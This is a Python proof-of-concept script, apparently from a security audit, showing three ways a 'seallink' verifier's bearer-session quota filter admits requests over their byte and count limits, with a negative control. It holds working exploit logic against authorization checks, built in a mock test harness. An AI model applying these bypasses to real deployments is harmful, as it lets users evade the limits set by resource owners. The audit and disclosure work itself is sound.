#!/usr/bin/env python3
"""
PoC for H-S5-06 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
`F-31(b)` multi-capability bearer-session quota filter (`tools/seallink_verifier.py:20236-20264`,
`SPEC-06 §5` L191) silently suppresses applicable `session.quotas` in THREE distinct ways:
  Exploit A — Cross-action shared session quota suppressed via `other_action_only_3tuples`:
    Grant has `cap[0] = mail/send` with `seallink/bytes(mailbox:id/alice:primary, max="1000")` and
    `cap[1] = mail/read` (no bytes quota); session pins `bytes(max="1000")`. Calling `mail/read`
    with `max_bytes="5000"` (`size_bytes=5000 > 1000`) is ADMITTED with ZERO bytes debit!
  Exploit B — Hierarchical `mailbox:`/`station:`/`ward:` prefix scope dead zone:
    Grant has two `mail/read` caps (`primary` with account-wide `bytes("mailbox:id/alice", max="1000")`
    and `secondary` without it). Calling `mail/read` on `secondary` hits clause (iii)'s
    `not resource.startswith("mailbox:")` exclusion and ADMITS 5000 B (> 1000 B cap)!
  Exploit C — `seallink/count` omitted from clause (iii):
    Grant has two `mail/read` caps (`primary` with global `count("global-reads", max="2")` and
    `secondary` without it). Calling `mail/read` on `secondary` ignores `global-reads (max=2)`
    and ADMITS 10+ reads!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-06:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-06:{lbl}".encode("utf-8")).hex()


def _setup_fixture(
    tag: str,
    capabilities: list[dict[str, Any]],
    session_quotas: list[dict[str, Any]],
) -> tuple[Tier1Verifier, ChainView, FencedJournal, dict[str, Any], dict[str, Any], str, str]:
    ver = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "bearer-sessions"},
    )
    k_own = _kp(f"{tag}-own")
    k_gr = _kp(f"{tag}-gr")
    k_rcpt = _kp(f"{tag}-rcpt")
    k_exec_own = _kp(f"{tag}-exec-own")
    k_exec_key = _kp(f"{tag}-exec-key")
    k_gseal = _kp(f"{tag}-gseal")
    fund_k = _kp(f"{tag}-fund")

    tip_h = 750000
    now = 1770000000
    blks = {_h32(f"{tag}-blk-{h}"): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_txid = _h32(f"{tag}-fund-tx")
    gseal_txid = _h32(f"{tag}-gseal-tx")
    ganc_txid = _h32(f"{tag}-ganc-tx")

    alice_reg = {"txid": _h32(f"{tag}-alice-reg"), "vout": 0}
    alice_pin = {"name": "id/alice", "owner_policy": k_own["owner_pol"], "registration": alice_reg}
    exec_reg = {"txid": _h32(f"{tag}-exec-reg"), "vout": 0}
    exec_pin = {"name": "id/mail-svc", "owner_policy": k_exec_own["owner_pol"], "registration": exec_reg}

    alice_man = {
        "network": "main",
        "owner": "id/alice",
        "providers": [
            {"label": "primary", "provider": exec_pin, "service_type": "mail"},
            {"label": "secondary", "provider": exec_pin, "service_type": "mail"},
        ],
        "seq": 1,
        "type": "seallink-manifest/1",
    }
    alice_man_sha = sl.content_addr(alice_man)
    alice_hist = make_name_history(
        "id/alice", alice_reg, k_own["owner_pol"],
        {"link": {"grant": k_gr["xonly"]}, "m": {"h": alice_man_sha, "s": 1}},
        first_height=tip_h - 2000, update_height=tip_h - 1000,
    )
    for u in alice_hist["updates"]:
        u["block_hash"] = _h32(f"{tag}-blk-{u['confirmed_height']}")
        u["block_time"] = btimes[str(u["confirmed_height"])]

    gp: dict[str, Any] = {
        "capabilities": capabilities,
        "executor": {"key": k_exec_key["xonly"], "name": "id/mail-svc"},
        "genesis": GENESIS,
        "issuer": {**alice_pin, "role_policy": {"m": 1, "pks": [k_gr["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 5,
        "recent_block": _h32(f"{tag}-blk-{tip_h - 10}"),
        "recipient": {"key": k_rcpt["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_gseal["owner_pol"], "txid": gseal_txid, "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    g_env = sl.sign_envelope(gp, [k_gr["sk"]])
    gid = sl.object_id(gp)
    iss_commit = sl.signing_digest(
        {"genesis": GENESIS, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}
    ).hex()

    ch = ChainView({
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _h32(f"{tag}-blk-{tip_h}"),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _h32(f"{tag}-blk-{tip_h}")},
            "end": {"height": tip_h, "hash": _h32(f"{tag}-blk-{tip_h}")},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _h32(f"{tag}-blk-{tip_h}"), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _h32(f"{tag}-blk-{tip_h}"), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {"id/alice": alice_hist},
        "txs": {
            fund_txid: {
                "block_hash": _h32(f"{tag}-blk-{tip_h - 2500}"),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}},
            },
            gseal_txid: {
                "block_hash": _h32(f"{tag}-blk-{tip_h - 8}"),
                "block_time": btimes[str(tip_h - 8)],
                "confirmed_height": tip_h - 8,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": k_gseal["spk"], "value_sat": 1000},
                    "1": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000},
                },
            },
            ganc_txid: {
                "block_hash": _h32(f"{tag}-blk-{tip_h - 6}"),
                "block_time": btimes[str(tip_h - 6)],
                "confirmed_height": tip_h - 6,
                "inputs": [make_segwit_input(gseal_txid, 1, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, iss_commit).hex(), "value_sat": 0}},
            },
        },
    })
    ecfg = {
        "name": "id/mail-svc",
        "key": k_exec_key["xonly"],
        "pin": exec_pin,
        "mailbox_bindings": {
            "mailbox:id/alice:primary": {"name": "id/alice", "registration": alice_reg},
            "mailbox:id/alice:secondary": {"name": "id/alice", "registration": alice_reg},
        },
    }
    j = FencedJournal(_h32(f"{tag}-j"), chain_scope=("main", GENESIS))
    sb = _h32(f"{tag}-sb")
    open_p = {
        "executor": {"key": k_exec_key["xonly"], "name": "id/mail-svc"},
        "exp": now + 600,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": _h32(f"{tag}-n"),
        "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": ganc_txid}],
        "quotas": session_quotas,
        "slot_binding": sb,
        "type": "seallink-session-open/1",
    }
    r_open = ver.verify_session_open(
        sl.sign_envelope(open_p, [k_rcpt["sk"]]),
        {"grants": [g_env], "manifests": {"id/alice": alice_man}},
        ch, j, ecfg,
    )
    assert r_open.verdict == "ADMIT", f"{tag} session open failed: {r_open}"
    return ver, ch, j, g_env, {"ecfg": ecfg, "manifests": {"id/alice": alice_man}}, r_open.details["bearer_token"], sb


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    mb1 = "mailbox:id/alice:primary"
    mb2 = "mailbox:id/alice:secondary"

    # --- EXPLOIT A: Cross-action shared session quota suppressed via other_action_only_3tuples ---
    caps_a = [
        {
            "action": "mail/send",
            "quotas": [
                {"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"},
                {"kind": "seallink/bytes", "max": "1000", "resource": mb1, "unit": "bytes", "window": "term"},
            ],
            "target": mb1,
            "where": {},
        },
        {
            "action": "mail/read",
            "quotas": [{"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"}],
            "target": mb1,
            "where": {},
        },
    ]
    sq_a = [
        {"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"},
        {"kind": "seallink/bytes", "max": "1000", "resource": mb1, "unit": "bytes", "window": "term"},
    ]
    ver_a, ch_a, j_a, g_a, ctx_a, tok_a, sb_a = _setup_fixture("expA", caps_a, sq_a)
    # 5000 bytes > 1000 bytes session cap on mb1, yet ADMITTED because bytes is in other_action_only_3tuples!
    r_a = ver_a.verify_bearer_session(
        tok_a, sb_a, ch_a, j_a,
        grant_env=g_a, presented_manifests=ctx_a["manifests"], executor_cfg=ctx_a["ecfg"],
        action="mail/read", target=mb1,
        arguments={"folder": "inbox", "max_bytes": "5000", "message_id": "m1"},
        actual_message_meta={"folder": "inbox", "size_bytes": 5000},
    )
    assert r_a.verdict == "ADMIT", f"Expected Exploit A cross-action bypass ADMIT, got {r_a}"
    assert all(d["quota_kind"] != "seallink/bytes" for d in j_a.entries[-1]["body"]["debits"]), (
        "Expected zero bytes debit on session-use entry!"
    )

    # --- EXPLOIT B: Hierarchical mailbox: prefix dead zone (clauses ii & iii) ---
    caps_b = [
        {
            "action": "mail/read",
            "quotas": [
                {"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"},
                {"kind": "seallink/bytes", "max": "1000", "resource": "mailbox:id/alice", "unit": "bytes", "window": "term"},
            ],
            "target": mb1,
            "where": {},
        },
        {
            "action": "mail/read",
            "quotas": [{"kind": "seallink/count", "max": "50", "resource": mb2, "unit": "messages", "window": "term"}],
            "target": mb2,
            "where": {},
        },
    ]
    sq_b = [
        {"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"},
        {"kind": "seallink/count", "max": "50", "resource": mb2, "unit": "messages", "window": "term"},
        {"kind": "seallink/bytes", "max": "1000", "resource": "mailbox:id/alice", "unit": "bytes", "window": "term"},
    ]
    ver_b, ch_b, j_b, g_b, ctx_b, tok_b, sb_b = _setup_fixture("expB", caps_b, sq_b)
    r_b = ver_b.verify_bearer_session(
        tok_b, sb_b, ch_b, j_b,
        grant_env=g_b, presented_manifests=ctx_b["manifests"], executor_cfg=ctx_b["ecfg"],
        action="mail/read", target=mb2,
        arguments={"folder": "inbox", "max_bytes": "5000", "message_id": "m2"},
        actual_message_meta={"folder": "inbox", "size_bytes": 5000},
    )
    assert r_b.verdict == "ADMIT", f"Expected Exploit B mailbox: prefix bypass ADMIT, got {r_b}"
    assert all(d["resource"] != "mailbox:id/alice" for d in j_b.entries[-1]["body"]["debits"])

    # --- EXPLOIT C: seallink/count global resource omitted from clause (iii) ---
    caps_c = [
        {
            "action": "mail/read",
            "quotas": [
                {"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"},
                {"kind": "seallink/count", "max": "2", "resource": "global-reads", "unit": "messages", "window": "term"},
            ],
            "target": mb1,
            "where": {},
        },
        {
            "action": "mail/read",
            "quotas": [{"kind": "seallink/count", "max": "50", "resource": mb2, "unit": "messages", "window": "term"}],
            "target": mb2,
            "where": {},
        },
    ]
    sq_c = [
        {"kind": "seallink/count", "max": "50", "resource": mb1, "unit": "messages", "window": "term"},
        {"kind": "seallink/count", "max": "50", "resource": mb2, "unit": "messages", "window": "term"},
        {"kind": "seallink/count", "max": "2", "resource": "global-reads", "unit": "messages", "window": "term"},
    ]
    ver_c, ch_c, j_c, g_c, ctx_c, tok_c, sb_c = _setup_fixture("expC", caps_c, sq_c)
    # 5 calls on mb2 ALL ADMITTED despite global-reads session cap == 2!
    for idx in range(5):
        r_c = ver_c.verify_bearer_session(
            tok_c, sb_c, ch_c, j_c,
            grant_env=g_c, presented_manifests=ctx_c["manifests"], executor_cfg=ctx_c["ecfg"],
            action="mail/read", target=mb2,
            arguments={"folder": "inbox", "message_id": f"mc-{idx}"},
            actual_message_meta={"folder": "inbox", "size_bytes": 100},
        )
        assert r_c.verdict == "ADMIT", f"Exploit C call #{idx+1} failed: {r_c}"

    # --- NEGATIVE CONTROL: Same-action global seallink/bytes (NOT starting with mailbox:) IS enforced! ---
    caps_nc = copy.deepcopy(caps_b)
    caps_nc[0]["quotas"][1]["resource"] = "org-bandwidth"
    sq_nc = copy.deepcopy(sq_b)
    sq_nc[2]["resource"] = "org-bandwidth"
    ver_nc, ch_nc, j_nc, g_nc, ctx_nc, tok_nc, sb_nc = _setup_fixture("nc", caps_nc, sq_nc)
    r_nc = ver_nc.verify_bearer_session(
        tok_nc, sb_nc, ch_nc, j_nc,
        grant_env=g_nc, presented_manifests=ctx_nc["manifests"], executor_cfg=ctx_nc["ecfg"],
        action="mail/read", target=mb2,
        arguments={"folder": "inbox", "max_bytes": "5000", "message_id": "mnc"},
        actual_message_meta={"folder": "inbox", "size_bytes": 5000},
    )
    assert r_nc.verdict == "REFUSE" and r_nc.refusal_code == "QUOTA_EXCEEDED", (
        f"Negative control: non-prefixed same-action seallink/bytes must refuse QUOTA_EXCEEDED, got {r_nc}"
    )

    print("PASS H-S5-06 (Class I, HIGH): All 3 F-31(b) bearer-session quota filter bypasses (cross-action, mailbox: prefix dead zone, global seallink/count) confirmed live.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
